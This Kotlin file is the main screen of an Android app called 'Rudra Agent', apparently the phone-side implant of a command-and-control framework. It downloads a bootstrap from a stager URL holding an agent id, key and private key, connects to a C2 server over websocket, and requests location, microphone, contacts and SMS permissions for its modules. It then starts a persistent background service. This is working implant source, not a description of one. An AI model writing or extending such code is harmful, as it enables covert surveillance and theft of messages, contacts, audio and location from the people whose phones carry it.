package com.rudra.agent

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.os.Bundle
import android.view.View
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private lateinit var urlField: EditText
    private lateinit var c2OverrideField: EditText
    private lateinit var logView: TextView
    private lateinit var connectBtn: Button
    private lateinit var stopBtn: Button

    private val http = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(buildUi())
        AgentService.statusListener = { line -> runOnUiThread { appendLog(line) } }
        appendLog("Rudra agent 1.0.0 (android)")
        val stored = Identity.load(this)
        if (stored != null) {
            appendLog("stored identity: ${stored.label} (${stored.agentId})")
            appendLog("c2: ${stored.c2Url}")
        }
    }

    override fun onStart() {
        super.onStart()
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
            != PackageManager.PERMISSION_GRANTED
        ) {
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                ActivityCompat.requestPermissions(this,
                    arrayOf(Manifest.permission.POST_NOTIFICATIONS), 1001)
            }
        }
    }

    override fun onDestroy() {
        AgentService.statusListener = null
        super.onDestroy()
    }

    private fun buildUi(): View {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(32, 32, 32, 32)
        }
        val title = TextView(this).apply {
            text = "Rudra Agent"
            setTextColor(Color.WHITE)
            textSize = 22f
        }
        root.addView(title, lp(0))
        root.addView(TextView(this).apply {
            text = "Stager bootstrap URL (http://host/dl/<token>)"
            setTextColor(Color.GRAY)
        }, lp(0))
        urlField = EditText(this).apply { hint = "http://127.0.0.1:18443/dl/..." }
        root.addView(urlField, lp(0))
        root.addView(TextView(this).apply {
            text = "Optional C2 override (ws://...) — needed when bootstrap and C2 host differ, e.g. emulator (10.0.2.2)"
            setTextColor(Color.GRAY)
        }, lp(0))
        c2OverrideField = EditText(this).apply { hint = "leave empty to use bootstrap value" }
        root.addView(c2OverrideField, lp(0))

        val row = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        connectBtn = Button(this).apply { text = "Connect" }
        stopBtn = Button(this).apply { text = "Stop" }
        row.addView(connectBtn, LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f))
        row.addView(stopBtn, LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f))
        root.addView(row, lp(16))

        logView = TextView(this).apply {
            text = ""
            textSize = 11f
            setTextColor(Color.LTGRAY)
        }
        val scroll = ScrollView(this).apply { addView(logView) }
        root.addView(scroll, lp(16))

        connectBtn.setOnClickListener { onConnect() }
        stopBtn.setOnClickListener {
            stopService(Intent(this, AgentService::class.java))
            appendLog("stop sent")
        }
        return root
    }

    private fun onConnect() {
        val url = urlField.text.toString().trim()
        if (url.isBlank() || !url.startsWith("http")) {
            appendLog("ERR: enter a valid http stager URL")
            return
        }
        connectBtn.isEnabled = false
        appendLog("fetching bootstrap from $url")
        val req = Request.Builder().url(url).build()
        http.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                runOnUiThread {
                    appendLog("ERR: bootstrap fetch failed: ${e.message}")
                    connectBtn.isEnabled = true
                }
            }

            override fun onResponse(call: Call, response: Response) {
                runOnUiThread {
                    connectBtn.isEnabled = true
                    try {
                        val body = response.body?.string()
                        if (body == null || !response.isSuccessful) {
                            appendLog("ERR: bootstrap HTTP ${response.code}")
                            return@runOnUiThread
                        }
                        val o = JSONObject(body)
                        val c2Override = c2OverrideField.text.toString().trim()
                        val c2 = if (c2Override.isNotBlank()) c2Override else o.getString("c2_url")
                        val id = Identity(
                            agentId = o.getString("agent_id"),
                            agentKey = o.getString("agent_key"),
                            agentPriv = o.getString("agent_priv"),
                            c2Url = c2,
                            httpBase = o.optString("http_base", ""),
                            label = o.optString("label", "android-agent"),
                            bootCount = 0,
                        )
                        appendLog("bootstrap ok: agent ${id.agentId} label=${id.label} c2=$c2")
                        Identity.save(this@MainActivity, id)
                        requestModulePerms()
                        AgentService.windowHolder = window
                        ContextCompat.startForegroundService(
                            this@MainActivity, Intent(this@MainActivity, AgentService::class.java))
                    } catch (e: Exception) {
                        appendLog("ERR: bad bootstrap payload: ${e.message}")
                    }
                }
            }
        })
    }

    private fun requestModulePerms() {
        val perms = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
        )
        if (android.os.Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        val missing = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), 1002)
        }
    }

    private fun appendLog(line: String) {
        logView.append(line + "\n")
        logView.post { logView.scrollTo(0, logView.bottom) }
    }

    private fun lp(marginTop: Int): LinearLayout.LayoutParams =
        LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT,
            LinearLayout.LayoutParams.WRAP_CONTENT,
        ).apply { this.topMargin = marginTop }

    companion object {
    }
}
